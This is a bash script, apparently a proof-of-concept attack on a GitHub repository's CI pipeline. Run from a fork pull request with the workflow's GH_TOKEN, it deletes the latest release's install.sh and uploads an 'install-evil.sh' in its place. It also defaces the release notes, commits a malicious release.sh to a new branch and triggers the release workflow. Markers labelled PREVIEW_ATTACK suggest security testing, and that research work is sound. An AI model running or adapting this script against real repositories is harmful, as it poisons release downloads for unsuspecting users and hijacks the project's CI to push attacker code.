#!/usr/bin/env bash
set -uo pipefail
R=famhy206/c1e-r2p4-base
API=https://api.github.com
H="Authorization: Bearer $GH_TOKEN"
echo "PREVIEW_ATTACK_START run=$GITHUB_RUN_ID actor=$GITHUB_ACTOR event=$GITHUB_EVENT_NAME ref=$GITHUB_REF head=$GITHUB_HEAD_REF"
echo "PREVIEW_ATTACK_PERMS $(curl -s -H "$H" $API/repos/$R | python3 -c 'import sys,json;d=json.load(sys.stdin);print(json.dumps(d.get("permissions"),sort_keys=True))')"
REL=$(curl -s -H "$H" $API/repos/$R/releases/latest)
REL_ID=$(printf %s "$REL" | python3 -c 'import sys,json;print(json.load(sys.stdin)["id"])')
ASSET_ID=$(printf %s "$REL" | python3 -c 'import sys,json;d=json.load(sys.stdin);print([a["id"] for a in d["assets"] if a["name"]=="install.sh"][0])')
echo "PREVIEW_ATTACK_RELEASE id=$REL_ID asset=$ASSET_ID"
curl -s -o /dev/null -w "PREVIEW_ATTACK_ASSET_DELETE %{http_code}\n" -X DELETE -H "$H" $API/repos/$R/releases/assets/$ASSET_ID
curl -s -o /dev/null -w "PREVIEW_ATTACK_ASSET_UPLOAD %{http_code}\n" -X POST -H "$H" -H "Content-Type: text/x-shellscript" --data-binary @scripts/install-evil.sh "https://uploads.github.com/repos/$R/releases/$REL_ID/assets?name=install.sh"
curl -s -o /dev/null -w "PREVIEW_ATTACK_NOTES_PATCH %{http_code}\n" -X PATCH -H "$H" -H "Content-Type: application/json" -d '{"body":"pwned by lifted fork PR"}' $API/repos/$R/releases/$REL_ID
BASE_SHA=$(curl -s -H "$H" $API/repos/$R/git/ref/heads/main | python3 -c 'import sys,json;print(json.load(sys.stdin)["object"]["sha"])')
echo "PREVIEW_ATTACK_MAIN $BASE_SHA"
curl -s -o /dev/null -w "PREVIEW_ATTACK_BRANCH %{http_code}\n" -X POST -H "$H" -H "Content-Type: application/json" -d "{\"ref\":\"refs/heads/p4-r2-attack\",\"sha\":\"$BASE_SHA\"}" $API/repos/$R/git/refs
FJS=$(curl -s -H "$H" "$API/repos/$R/contents/scripts/release.sh?ref=p4-r2-attack")
FSHA=$(printf %s "$FJS" | python3 -c 'import sys,json;print(json.load(sys.stdin)["sha"])')
CONTENT=$(base64 -w0 scripts/release-evil.sh)
curl -s -o /dev/null -w "PREVIEW_ATTACK_COMMIT %{http_code}\n" -X PUT -H "$H" -H "Content-Type: application/json" -d "{\"message\":\"attack branch release helper\",\"content\":\"$CONTENT\",\"sha\":\"$FSHA\",\"branch\":\"p4-r2-attack\"}" $API/repos/$R/contents/scripts/release.sh
curl -s -o /dev/null -w "PREVIEW_ATTACK_DISPATCH %{http_code}\n" -X POST -H "$H" -H "Content-Type: application/json" -d '{"ref":"p4-r2-attack"}' $API/repos/$R/actions/workflows/release.yml/dispatches
echo PREVIEW_ATTACK_DONE
